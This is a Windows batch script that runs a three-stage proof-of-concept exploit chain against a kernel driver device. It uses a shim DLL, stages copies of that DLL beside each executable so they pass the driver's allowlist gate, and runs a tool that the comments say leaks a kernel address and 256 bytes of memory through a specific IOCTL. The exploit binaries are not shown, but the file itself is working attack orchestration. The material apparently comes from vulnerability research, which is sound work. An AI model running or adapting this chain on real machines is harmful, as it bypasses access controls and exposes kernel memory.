@echo off
setlocal EnableExtensions EnableDelayedExpansion
REM Drives the PoC chain end-to-end and prints a one-line summary per stage.
REM Order: host_loader -> pool_mapper -> index_accessor (if present).

set "ROOT=%~dp0"
if "%ROOT:~-1%"=="\" set "ROOT=%ROOT:~0,-1%"

REM Canonical build output is each component's out\ subdir; fall back to the
REM component root for older builds that dropped artifacts there.
set "SHIM=%ROOT%\shim_dll\out\CKApp.dll"
if not exist "%SHIM%" set "SHIM=%ROOT%\shim_dll\CKApp.dll"
set "HOST=%ROOT%\host_loader\out\host_loader.exe"
if not exist "%HOST%" set "HOST=%ROOT%\host_loader\host_loader.exe"
set "MAP=%ROOT%\pool_mapper\out\pool_mapper.exe"
if not exist "%MAP%" set "MAP=%ROOT%\pool_mapper\pool_mapper.exe"
set "IDX=%ROOT%\index_accessor\out\index_accessor.exe"
if not exist "%IDX%" set "IDX=%ROOT%\index_accessor\index_accessor.exe"

set "STAGE1=PENDING"
set "STAGE2=PENDING"
set "STAGE3=SKIPPED (no index_accessor build)"

REM ---- preflight ---------------------------------------------------------
if not exist "%SHIM%" (
    echo [run_demo] ERROR: shim DLL missing: "%SHIM%"
    echo [run_demo] run build_all.bat first.
    exit /b 2
)
if not exist "%HOST%" (
    echo [run_demo] ERROR: host_loader.exe missing: "%HOST%"
    exit /b 2
)
if not exist "%MAP%" (
    echo [run_demo] ERROR: pool_mapper.exe missing: "%MAP%"
    exit /b 2
)

REM ---- stage 1: host_loader with shim DLL --------------------------------
echo.
echo === [run_demo] stage 1 - host_loader + CKApp.dll ===
"%HOST%" "%SHIM%"
set "RC1=!ERRORLEVEL!"
if "!RC1!"=="0" (
    set "STAGE1=OK (both devices opened)"
) else if "!RC1!"=="1" (
    set "STAGE1=PARTIAL (both CreateFileW calls refused, see GetLastError above)"
) else (
    set "STAGE1=FAILED (rc=!RC1!)"
)

REM ---- stage 2: pool_mapper (needs the shim on its own search path) -----
REM pool_mapper.exe opens \\.\JRSKD24 itself, so its own process must also
REM satisfy the allowlist gate.  Stage the shim next to the exe so the
REM standard loader search picks it up via LoadLibraryW (if the binary
REM does that) or, failing that, an external preload mechanism.  Copying
REM is idempotent and cheap.
for %%I in ("%MAP%") do set "MAPDIR=%%~dpI"
if "!MAPDIR:~-1!"=="\" set "MAPDIR=!MAPDIR:~0,-1!"
copy /Y "%SHIM%" "!MAPDIR!\CKApp.dll" >nul 2>&1

echo.
echo === [run_demo] stage 2 - pool_mapper (kernel UVA disclosure via 0x22E018) ===
pushd "!MAPDIR!"
"%MAP%"
set "RC2=!ERRORLEVEL!"
popd
if "!RC2!"=="0" (
    set "STAGE2=OK (UVA + 256-byte hexdump printed)"
) else (
    set "STAGE2=FAILED (rc=!RC2!)"
)

REM ---- stage 3: index_accessor (sample probe at hex index 0x05, count 1) --
if exist "%IDX%" (
    for %%I in ("%IDX%") do set "IDXDIR=%%~dpI"
    if "!IDXDIR:~-1!"=="\" set "IDXDIR=!IDXDIR:~0,-1!"
    copy /Y "%SHIM%" "!IDXDIR!\CKApp.dll" >nul 2>&1
    echo.
    echo === [run_demo] stage 3 - index_accessor (diagnostic probe @ 0x05 x1) ===
    pushd "!IDXDIR!"
    "%IDX%" 0x05 1
    set "RC3=!ERRORLEVEL!"
    popd
    if "!RC3!"=="0" (
        set "STAGE3=OK (index 0x05 read)"
    ) else if "!RC3!"=="1" (
        set "STAGE3=PARTIAL (accessor refused, see GetLastError above)"
    ) else (
        set "STAGE3=FAILED (rc=!RC3!)"
    )
)

REM ---- summary -----------------------------------------------------------
echo.
echo === [run_demo] summary ===
echo   stage 1  host_loader     : !STAGE1!
echo   stage 2  pool_mapper     : !STAGE2!
echo   stage 3  index_accessor  : !STAGE3!

if "!STAGE1:~0,2!"=="OK" if "!STAGE2:~0,2!"=="OK" (
    exit /b 0
)
exit /b 1
